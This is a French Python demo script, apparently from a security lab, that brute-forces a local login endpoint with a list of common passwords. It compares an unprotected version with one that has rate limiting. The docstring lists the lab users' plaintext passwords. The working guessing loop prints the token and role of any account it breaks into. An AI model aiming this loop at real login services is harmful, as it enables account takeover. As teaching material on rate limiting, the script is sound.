#!/usr/bin/env python3
"""
Démonstration de l'attaque Brute Force
Montre comment un attaquant peut trouver un mot de passe sur V1

Mots de passe réels dans la base:
- ibnou: pwd123
- rachidatou: user123
- marmoha: hacker123
- moussa: pwd123
- mahamadou: pwd123
"""
import requests
import time

# Liste de mots de passe courants
COMMON_PASSWORDS = [
    '123456', 'password', 'admin', '12345678', 'qwerty',
    '123', 'abc123', 'password123', 'admin123', '1234',
    'pwd123', 'hacker123', 'test123', 'user123', 'pass123'
]

def test_bruteforce_v1():
    """Test brute force sur V1 - trouve réellement le mot de passe"""
    print("╔═══════════════════════════════════════════════════════════╗")
    print("║  DÉMONSTRATION ATTAQUE BRUTE FORCE - V1 (VULNÉRABLE)     ║")
    print("╚═══════════════════════════════════════════════════════════╝\n")
    
    target_username = "marmoha"
    print(f"🎯 Cible: {target_username}")
    print(f"📋 Liste de mots de passe à tester: {len(COMMON_PASSWORDS)} entrées\n")
    print("⏳ Lancement de l'attaque...\n")
    
    for i, password in enumerate(COMMON_PASSWORDS, 1):
        try:
            response = requests.post(
                'http://127.0.0.1:8000/login',
                json={'username': target_username, 'password': password},
                timeout=5
            )
            
            if response.status_code == 200:
                data = response.json()
                if data.get('success') and 'token' in data:
                    print(f"\n🚨 ═══════════════════════════════════════════ 🚨")
                    print(f"🚨  MOT DE PASSE TROUVÉ À LA TENTATIVE {i}!  🚨")
                    print(f"🚨 ═══════════════════════════════════════════ 🚨\n")
                    print(f"   👤 Utilisateur: {data.get('username')}")
                    print(f"   🔑 Mot de passe: {password}")
                    print(f"   🎫 Token: {data.get('token', '')[:50]}...")
                    print(f"   🆔 User ID: {data.get('user_id')}")
                    print(f"   👑 Rôle: {data.get('role')}\n")
                    print(f"⚠️  ATTAQUE RÉUSSIE! Compte compromis en {i} tentatives.")
                    print(f"⚠️  Protection V1: AUCUNE - Aucune limite de tentatives!\n")
                    return True
                else:
                    print(f"❌ Tentative {i}/{len(COMMON_PASSWORDS)}: '{password}' → Échec (credentials invalides)")
            else:
                print(f"❌ Tentative {i}/{len(COMMON_PASSWORDS)}: '{password}' → Échec (Status: {response.status_code})")
                
        except requests.RequestException as e:
            print(f"⚠️  Erreur: {e}")
            return False
        
        time.sleep(0.1)  # Petit délai pour ne pas surcharger
    
    print(f"\n⚠️  Mot de passe non trouvé dans la liste de {len(COMMON_PASSWORDS)} mots de passe courants.")
    return False

def test_bruteforce_v2():
    """Test brute force sur V2 - devrait être bloqué par rate limiting"""
    print("\n╔═══════════════════════════════════════════════════════════╗")
    print("║  DÉMONSTRATION ATTAQUE BRUTE FORCE - V2 (SÉCURISÉE)      ║")
    print("╚═══════════════════════════════════════════════════════════╝\n")
    
    target_username = "marmoha"
    print(f"🎯 Cible: {target_username}")
    print(f"🛡️  Protection attendue: Rate Limiting (max 5 tentatives)\n")
    print("⏳ Lancement de l'attaque...\n")
    
    for i, password in enumerate(COMMON_PASSWORDS[:10], 1):
        try:
            response = requests.post(
                'http://127.0.0.1:8000/token',
                data={'username': target_username, 'password': password},
                headers={'Content-Type': 'application/x-www-form-urlencoded'},
                timeout=5
            )
            
            if response.status_code == 429:
                print(f"\n🛡️  ════════════════════════════════════════")
                print(f"🛡️   ATTAQUE BLOQUÉE À LA TENTATIVE {i}!  ")
                print(f"🛡️  ════════════════════════════════════════\n")
                print(f"   ✅ Protection V2: Rate Limiting actif")
                print(f"   ✅ HTTP 429 - Too Many Requests")
                print(f"   ✅ Compte sécurisé: {target_username}\n")
                print(f"   📊 Tentatives avant blocage: {i}")
                print(f"   🔒 Le compte est protégé contre le brute force!\n")
                return True
            elif response.status_code == 200:
                data = response.json()
                if 'access_token' in data:
                    print(f"🚨 ALERTE: Mot de passe trouvé à la tentative {i}: '{password}'")
                    return False
                else:
                    print(f"❌ Tentative {i}: '{password}' → Échec")
            else:
                print(f"❌ Tentative {i}: '{password}' → Échec (Status: {response.status_code})")
                
        except requests.RequestException as e:
            print(f"⚠️  Erreur: {e}")
            return False
        
        time.sleep(0.1)
    
    print(f"\n⚠️  Pas de rate limiting détecté après {i} tentatives!")
    return False

if __name__ == "__main__":
    print("\n" + "="*65)
    print("  COMPARAISON SÉCURITÉ: ATTAQUE BRUTE FORCE V1 vs V2")
    print("="*65 + "\n")
    
    # Test V1
    test_bruteforce_v1()
    
    print("\n" + "-"*65 + "\n")
    
    # Test V2
    test_bruteforce_v2()
    
    print("\n" + "="*65)
    print("  CONCLUSION:")
    print("  - V1: ⚠️  VULNÉRABLE - Mot de passe trouvé par brute force")
    print("  - V2: ✅ SÉCURISÉE - Rate limiting bloque l'attaque")
    print("="*65 + "\n")
